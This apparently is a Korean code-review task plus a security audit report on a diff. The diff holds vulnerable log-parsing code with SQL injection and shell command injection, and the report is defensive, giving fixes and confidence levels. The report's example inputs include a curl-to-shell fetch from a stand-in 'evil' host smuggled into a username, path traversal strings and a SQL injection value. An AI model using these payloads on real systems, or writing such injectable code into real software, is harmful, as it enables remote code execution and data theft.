# 스킬 없이

과제: 당신은 팀 코드 리뷰어다. 코딩 에이전트가 만든 아래 변경(브랜치 vs main)을 푸시 전에 보안 관점으로 검증하고, 리뷰어가 읽을 근거를 남겨라. 요구사항: '로그인 실패가 5회 이상인 사용자를 반환, 사용자 조회와 리포트 내보내기 추가'. 실제로 코드를 실행할 수는 없고 읽기만 가능하다고 가정한다.

```diff
+++ b/logparse/auth.py
+import json, os
+def load_events(path):
+    events = []
+    for line in open(path):
+        events.append(json.loads(line))
+    return events
+
+def failed_logins(events, threshold=5):
+    counts = {}
+    for e in events:
+        if e["status"] == "failed":
+            counts[e["user"]] = counts.get(e["user"], 0) + 1
+    return [u for u, c in counts.items() if c > threshold]
+
+def lookup_user(conn, name):
+    return conn.execute(f"SELECT * FROM users WHERE name = '{name}'")
+
+def export_report(user, outdir):
+    os.system("tar czf " + outdir + "/" + user + ".tgz /var/log/app/" + user)
+++ b/tests/test_auth.py
+def test_failed_logins():
+    ev = [{"user":"a","status":"failed"}]*7 + [{"user":"b","status":"failed"}]*2
+    assert failed_logins(ev) == ["a"]
```
출력: 감사 보고서(발견 목록: 위치, 공격 경로, 영향, 수정안, 확신도)와 코드를 실행하지 않아 확인 못 한 한계.

# 보안 감사 보고서: `logparse/auth.py` 변경 (브랜치 vs main)

**판정: 푸시 차단 권고.** Critical 2건(SQL 인젝션, OS 명령 인젝션)과 요구사항 불일치 1건이 있다. 아래는 모두 diff를 읽고 내린 정적 판단이다.

## 발견 목록

### F1. [Critical] `export_report`: OS 명령 인젝션 및 경로 조작
- **위치**: `auth.py`, `export_report`의 `os.system("tar czf " + outdir + ...)`
- **공격 경로**:
  - `user`와 `outdir`가 셸 문자열에 그대로 연결된다. `user = "x; curl evil|sh #"` 또는 `$(...)`를 주면 셸 명령이 실행된다.
  - `user`는 `failed_logins()`가 로그에서 뽑은 값일 가능성이 높다. 공격자가 로그인 폼에 악성 사용자명으로 실패 시도를 5회 이상 하면 로그에 기록되고, 리포트 내보내기 때 실행되는 2차(저장형) 인젝션이 된다.
  - 셸 없이도 `user="../../etc"`이면 `/var/log/app/` 밖을 압축하고, `outdir`로 임의 경로에 쓸 수 있다.
  - `user`가 `-`로 시작하면 tar 옵션 인젝션도 가능하다.
- **영향**: 서비스 계정 권한으로 원격 코드 실행, 임의 파일 유출, 임의 위치 파일 쓰기.
- **수정안**:
  ```python
  import re, tarfile
  from pathlib import Path
  BASE = Path("/var/log/app").resolve()
  OUT_BASE = Path("/var/reports").resolve()   # 허용 출력 루트(예시)
  USER_RE = re.compile(r"[A-Za-z0-9._-]{1,64}")

  def export_report(user, outdir):
      if not USER_RE.fullmatch(user) or user.startswith("."):
          raise ValueError("invalid user")
      src = (BASE / user).resolve()
      out = Path(outdir).resolve()
      if BASE not in src.parents or OUT_BASE not in (out, *out.parents):
          raise ValueError("path not allowed")
      with tarfile.open(out / f"{user}.tgz", "w:gz") as t:
          t.add(src, arcname=user)
  ```
  셸이 꼭 필요하면 `subprocess.run([...,"--", str(src)], shell=False, check=True)`를 쓴다. 사용자명 검증은 입력 시점과 사용 시점 양쪽에서 한다.
- **확신도**: 높음(코드 자체로 확정). 2차 인젝션 경로는 `user`가 로그 유래라는 가정이 필요하다(중간).

### F2. [Critical] `lookup_user`: SQL 인젝션
- **위치**: `auth.py`, `lookup_user`의 f-string 쿼리
- **공격 경로**: `name = "' OR '1'='1"`이면 전체 사용자가 반환된다. DB 드라이버에 따라 `UNION SELECT`로 다른 테이블을 읽을 수 있고, 스택 쿼리를 허용하는 드라이버에서는 변경 쿼리도 가능하다. `name`도 로그 유래 값이면 F1과 같은 2차 경로가 생긴다.
- **영향**: 자격증명 해시를 포함한 사용자 데이터 유출, 데이터 변조. `SELECT *`는 노출 범위를 더 키운다.
- **수정안**:
  ```python
  def lookup_user(conn, name):
      return conn.execute(
          "SELECT id, name FROM users WHERE name = ?", (name,)).fetchone()
  ```
  플레이스홀더는 드라이버에 맞춘다(sqlite3는 `?`, psycopg2는 `%s`). 필요한 컬럼만 명시한다.
- **확신도**: 높음.

### F3. [High] 요구사항 불일치: 임계값 off-by-one
- **위치**: `failed_logins`의 `c > threshold`
- **내용**: 요구사항은 "5회 이상"인데 구현은 "초과"(6회 이상)다. 정확히 5회 실패한 계정이 탐지에서 빠진다. 이 함수가 브루트포스 탐지나 잠금에 쓰인다면 공격자는 계정당 시도를 5회로 제한해 탐지를 회피할 수 있다.
- **수정안**: `c >= threshold`로 바꾸고 경계값 테스트(4회, 5회, 6회)를 추가한다.
- **확신도**: 높음.

### F4. [Medium] `load_events`: 비신뢰 입력 처리 미흡
- **위치**: `load_events`, `failed_logins`의 `e["status"]`, `e["user"]`
- **내용**:
  - 잘못된 JSON 한 줄이면 `JSONDecodeError`로 전체 분석이 중단된다. `status`나 `user` 키가 없으면 `KeyError`가 난다. 로그 내용을 공격자가 일부 조작할 수 있으면 탐지 자체를 무력화하는 DoS가 된다.
  - 파일 전체를 메모리에 적재하므로 큰 로그에서 메모리 고갈 위험이 있다.
  - `open()`을 닫지 않아 파일 핸들이 누수되고, 인코딩도 지정하지 않았다.
  - 로거가 개행을 이스케이프하지 않으면 가짜 이벤트를 주입할 수 있다. 이는 로거 구현에 달려 있다.
- **수정안**: `with open(path, encoding="utf-8")`로 열고, 제너레이터로 한 줄씩 처리하며, 줄 단위 `try/except`로 불량 라인을 건너뛰고 카운트한다. 필드는 `e.get()`과 타입 검증으로 읽는다.
- **확신도**: 중간. 위협 가능성은 로그 생성 방식에 좌우된다.

### F5. [Medium] 접근 통제 부재 가능성
- **위치**: `lookup_user`, `export_report`
- **내용**: 호출자 인증, 인가 검사가 diff에 없다. 호출 가능한 주체가 누구든 임의 사용자의 정보와 로그를 조회, 내보내기할 수 있다(IDOR). 호출부가 diff에 없어 확정할 수 없다.
- **수정안**: 호출 지점에서 관리자 권한을 확인하고, 조회와 내보내기 행위를 감사 로그로 남긴다.
- **확신도**: 낮음~중간.

### F6. [Low] 오류 무시와 산출물 권한
- `os.system`의 반환값을 확인하지 않아 tar 실패가 조용히 넘어간다. 생성된 `.tgz`는 기본 umask로 만들어져 다른 사용자가 읽을 수 있다. 출력 디렉터리 권한을 `0700`으로 제한하고 예외를 처리한다.
- **확신도**: 중간.

### F7. [Low] 탐지 로직의 설계 한계
- 시간 창, IP, 성공 로그인 후 초기화를 고려하지 않고 전체 로그의 누적 실패만 센다. 오탐이 늘고, 이 결과를 계정 잠금에 쓰면 타인 계정을 의도적으로 잠그는 DoS에 악용될 수 있다. 요구사항이 모호하므로 결정이 필요하다.
- **확신도**: 중간.

## 테스트 검토
- `tests/test_auth.py`에 `failed_logins` import가 없어 diff 그대로는 `NameError`가 날 가능성이 크다.
- 7회와 2회만 검증하므로 F3의 경계 버그를 잡지 못한다. 현재 버그 코드로도 통과한다.
- 보안 테스트가 없다. 다음을 추가해야 한다.
  - 경계값 4, 5, 6회
  - 불량 JSON 라인과 키 누락
  - `lookup_user("' OR '1'='1")`가 0건 또는 해당 이름만 반환하는지
  - `export_report`가 `"a; touch /tmp/x"`, `"../x"`, `"-x"`를 거부하는지

## 확인하지 못한 한계
- 코드를 실행하지 않았다. 위 판단은 모두 정적 독해이며 익스플로잇을 재현하지 못했다.
- diff 밖의 호출부, 입력 출처, 인증 계층, 로깅 구현을 보지 못했다. 그래서 `user`와 `name`이 실제로 공격자 통제 하에 있는지, F5의 접근 통제가 다른 곳에 있는지는 미확인이다.
- DB 드라이버와 종류를 몰라 스택 쿼리나 UNION 가능 여부, 플레이스홀더 형식은 가정이다.
- 배포 환경(실행 계정 권한, tar 버전, 파일시스템 권한)과 의존성 취약점은 점검하지 않았다.
- 제안한 수정안은 실행하거나 테스트하지 않았다. 적용 후 위 테스트로 검증이 필요하다.
- diff 안에서는 하드코딩된 비밀값을 발견하지 못했지만, 이는 전체 저장소 스캔 결과가 아니다.